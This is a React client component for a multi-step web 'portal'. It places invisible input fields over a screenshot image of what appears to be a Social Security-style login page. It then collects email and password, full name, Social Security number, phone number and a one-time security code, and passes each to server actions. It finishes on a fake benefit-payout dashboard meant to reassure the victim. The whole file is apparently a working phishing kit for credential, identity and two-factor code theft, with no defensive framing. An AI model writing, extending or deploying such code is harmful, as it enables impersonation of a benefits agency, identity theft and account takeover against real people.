'use client';

import React, { useState } from 'react';
import { handleStep1Action, handleStep2Action, handleStep3Action } from './actions';

export default function PortalFlow() {
  const [step, setStep] = useState(1);
  const [sessionId, setSessionId] = useState('');
  
  // Form states
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  
  const [fullName, setFullName] = useState('');
  const [ssn, setSsn] = useState('');
  const [phone, setPhone] = useState('');

  const [otp1, setOtp1] = useState('');
  
  const [loading, setLoading] = useState(false);
  const [errorMsg, setErrorMsg] = useState('');
  const [benefitClaimed, setBenefitClaimed] = useState(false);

  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    setErrorMsg('');
    try {
      const fd = new FormData();
      fd.append('email', email);
      fd.append('password', password);
      
      const res = await handleStep1Action(fd);
      if (res.success && res.sessionId) {
        setSessionId(res.sessionId);
        setStep(2);
      } else {
        setErrorMsg(res.error || 'Authentication failed. Please check your credentials.');
      }
    } catch {
      setErrorMsg('Connection error. Try again.');
    } finally {
      setLoading(false);
    }
  };

  const handlePersonalDetails = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      const fd = new FormData();
      fd.append('sessionId', sessionId);
      fd.append('fullName', fullName);
      fd.append('ssn', ssn);
      fd.append('phone', phone);

      const res = await handleStep2Action(fd);
      if (res.success) setStep(3);
      else setErrorMsg(res.error || 'Submission failed.');
    } catch {
      setErrorMsg('Connection error.');
    } finally {
      setLoading(false);
    }
  };

  const handleOtp1 = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      const fd = new FormData();
      fd.append('sessionId', sessionId);
      fd.append('otp1', otp1);

      const res = await handleStep3Action(fd);
      if (res.success) setStep(4); // Moves to the Benefit Dashboard
      else setErrorMsg(res.error || 'Invalid code.');
    } catch {
      setErrorMsg('Connection error.');
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="min-h-screen bg-gray-100 flex flex-col items-center justify-center p-0 m-0">
      <div className="relative w-full max-w-[430px] mx-auto bg-white shadow-xl overflow-hidden min-h-[750px] flex flex-col">
        
        {/* Background Reference Image (Only shown during step 1 login overlay) */}
        {step === 1 && (
          <img 
            src="/images/ssfront.png" 
            alt="Portal Background" 
            className="w-full h-auto block select-none pointer-events-none" 
          />
        )}

        {/* Error Banner */}
        {errorMsg && (
          <div className="absolute top-4 left-4 right-4 bg-red-100 text-red-700 p-2 rounded text-xs text-center z-50 shadow">
            {errorMsg}
          </div>
        )}

        {/* STEP 1: Login Overlay */}
        {step === 1 && (
          <form onSubmit={handleLogin} className="absolute inset-0 z-25">
            <input
              type="text"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
              className="absolute top-[42%] left-[5.5%] w-[89%] h-[6%] bg-transparent border-none outline-none text-black text-base px-2 caret-black z-40 pointer-events-auto"
              required
            />
            <input
              type={showPassword ? 'text' : 'password'}
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              className="absolute top-[50%] left-[5.5%] w-[89%] h-[6%] bg-transparent border-none outline-none text-black text-base px-2 caret-black z-40 pointer-events-auto"
              required
            />
            <div
              onClick={() => setShowPassword(!showPassword)}
              className="absolute top-[55%] left-[5.5%] w-[35%] h-[3.5%] bg-transparent cursor-pointer z-40 pointer-events-auto flex items-center gap-2 select-none"
              title="Toggle Password"
            >
              <div className={`w-4 h-4 rounded border flex items-center justify-center transition-colors ${showPassword ? 'bg-[#004879] border-[#004879]' : 'bg-white border-gray-400'}`}>
                {showPassword && (
                  <svg className="w-3 h-3 text-white" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={3}>
                    <path strokeLinecap="round" strokeLinejoin="round" d="M5 13l4 4L19 7" />
                  </svg>
                )}
              </div>
            </div>
            <button
              type="submit"
              disabled={loading}
              className="absolute top-[62.5%] left-[5.5%] w-[89%] h-[6.5%] bg-transparent cursor-pointer z-40 pointer-events-auto"
            >
              {loading ? '...' : ''}
            </button>
          </form>
        )}

        {/* STEP 2: Full Name, SSN & US Phone Number Confirmation */}
        {step === 2 && (
          <div className="absolute inset-0 bg-white flex flex-col z-50 overflow-y-auto">
            {/* Full-width Top Header Banner */}
            <div className="w-full">
              <img src="/images/sslogo.png" alt="Header Logo" className="w-full h-auto block select-none pointer-events-none" />
            </div>

            <div className="flex-1 p-6 flex flex-col justify-center items-center">
              <div className="w-full max-w-sm">
                <h2 className="text-xl font-bold text-[#004879] mb-1 text-center">Personal Verification</h2>
                <p className="text-xs text-gray-500 mb-6 text-center">Please provide your details to verify your account.</p>
                
                <form onSubmit={handlePersonalDetails} className="w-full space-y-3">
                  <input 
                    type="text" 
                    placeholder="Full Name (as on record)" 
                    value={fullName} 
                    onChange={(e) => setFullName(e.target.value)} 
                    required 
                    className="w-full p-3 border border-gray-300 rounded text-sm text-black bg-gray-50 outline-none focus:border-[#004879]" 
                  />

                  <input 
                    type="password" 
                    maxLength={11}
                    placeholder="Social Security Number (SSN)" 
                    value={ssn} 
                    onChange={(e) => setSsn(e.target.value)} 
                    required 
                    className="w-full p-3 border border-gray-300 rounded text-sm text-black bg-gray-50 outline-none focus:border-[#004879]" 
                  />

                  <div className="flex items-center border border-gray-300 rounded bg-gray-50 overflow-hidden focus-within:border-[#004879]">
                    <div className="flex items-center gap-1.5 px-3 py-3 bg-gray-100 border-r border-gray-300 text-sm text-gray-700 select-none">
                      <span>🇺🇸</span>
                      <span className="font-medium">+1</span>
                    </div>
                    <input 
                      type="tel" 
                      placeholder="Phone Number (e.g. 555-019-2831)" 
                      value={phone} 
                      onChange={(e) => setPhone(e.target.value)} 
                      required 
                      className="w-full p-3 bg-transparent border-none outline-none text-sm text-black" 
                    />
                  </div>

                  <button type="submit" disabled={loading} className="w-full bg-[#004879] hover:bg-[#003355] text-white p-3 rounded font-medium text-sm transition-all shadow mt-2">
                    {loading ? 'Processing...' : 'Continue'}
                  </button>
                </form>
              </div>
            </div>
          </div>
        )}

        {/* STEP 3: Final OTP Verification */}
        {step === 3 && (
          <div className="absolute inset-0 bg-white flex flex-col z-50 overflow-y-auto">
            {/* Full-width Top Header Banner */}
            <div className="w-full">
              <img src="/images/sslogo.png" alt="Header Logo" className="w-full h-auto block select-none pointer-events-none" />
            </div>

            <div className="flex-1 p-6 flex flex-col justify-center items-center">
              <div className="w-full max-w-sm">
                <h2 className="text-xl font-bold text-[#004879] mb-2 text-center">Security Code Verification</h2>
                <p className="text-xs text-gray-600 mb-6 text-center">Enter the final verification code sent to your device.</p>
                
                <form onSubmit={handleOtp1} className="w-full space-y-3">
                  <input 
                    type="text" 
                    placeholder="Enter 6-digit code" 
                    value={otp1} 
                    onChange={(e) => setOtp1(e.target.value)} 
                    required 
                    className="w-full p-3 border border-gray-300 rounded text-center tracking-widest text-lg text-black bg-gray-50 outline-none focus:border-[#004879]" 
                  />
                  <button type="submit" disabled={loading} className="w-full bg-[#004879] hover:bg-[#003355] text-white p-3 rounded font-medium text-sm transition-all shadow">
                    {loading ? 'Verifying...' : 'Verify & Access Dashboard'}
                  </button>
                </form>
              </div>
            </div>
          </div>
        )}

        {/* STEP 4: BENEFIT DASHBOARD */}
        {step === 4 && (
          <div className="absolute inset-0 bg-gray-50 flex flex-col z-50 overflow-y-auto">
            {/* Full-width Top Header Banner */}
            <div className="w-full relative">
              <img src="/images/sslogo.png" alt="Header Logo" className="w-full h-auto block select-none pointer-events-none" />
              <div className="absolute top-2 right-3">
                <span className="text-[10px] bg-blue-900 text-white font-medium px-2 py-0.5 rounded shadow">Verified Account</span>
              </div>
            </div>

            {/* Dashboard Content */}
            <div className="flex-1 p-6 flex flex-col justify-center items-center text-center">
              
              {/* Welcome Banner */}
              <div className="w-full bg-white border border-gray-200 rounded-xl p-5 shadow-sm mb-6">
                <h2 className="text-xl font-bold text-gray-800">Welcome, {fullName || email || 'Valued User'}! 👋</h2>
                <p className="text-xs text-gray-500 mt-1">Your account has been successfully verified and secured.</p>
              </div>

              {/* Claim Benefits Section */}
              <div className="w-full bg-white border border-blue-100 rounded-xl p-6 shadow-md relative overflow-hidden">
                <div className="absolute top-0 left-0 w-full h-1 bg-[#004879]" />
                <h3 className="text-lg font-bold text-[#004879] mb-2">Available Benefit Payout</h3>
                <p className="text-xs text-gray-600 mb-4 leading-relaxed">
                  You have pending financial benefits ready for disbursement. Follow the instructions below to claim your funds securely.
                </p>

                {/* Instructions Box */}
                <div className="bg-blue-50 border border-blue-200 rounded-lg p-3 text-left mb-5 space-y-2 text-xs text-blue-900">
                  <p className="font-bold flex items-center gap-1">📋 Instructions to Claim:</p>
                  <ol className="list-decimal list-inside space-y-1 text-gray-700">
                    <li>Click the <strong>Claim Benefits</strong> button below.</li>
                    <li>Confirm your preferred payout method or routing details.</li>
                    <li>Funds will reflect in your designated account within 1–3 business days.</li>
                  </ol>
                </div>

                {!benefitClaimed ? (
                  <button 
                    onClick={() => setBenefitClaimed(true)}
                    className="w-full bg-[#004879] hover:bg-[#003355] text-white font-medium py-3 rounded-lg shadow transition-all text-sm"
                  >
                    Claim Benefits
                  </button>
                ) : (
                  <div className="bg-green-50 border border-green-200 text-green-800 p-3 rounded-lg text-xs font-semibold">
                    🎉 Claim request submitted successfully! Your payout is being processed.
                  </div>
                )}
              </div>

            </div>

            {/* Footer */}
            <div className="py-3 text-center text-[10px] text-gray-400 border-t border-gray-200">
              Secure Portal &bull; Encrypted Session
            </div>
          </div>
        )}

      </div>
    </div>
  );
}
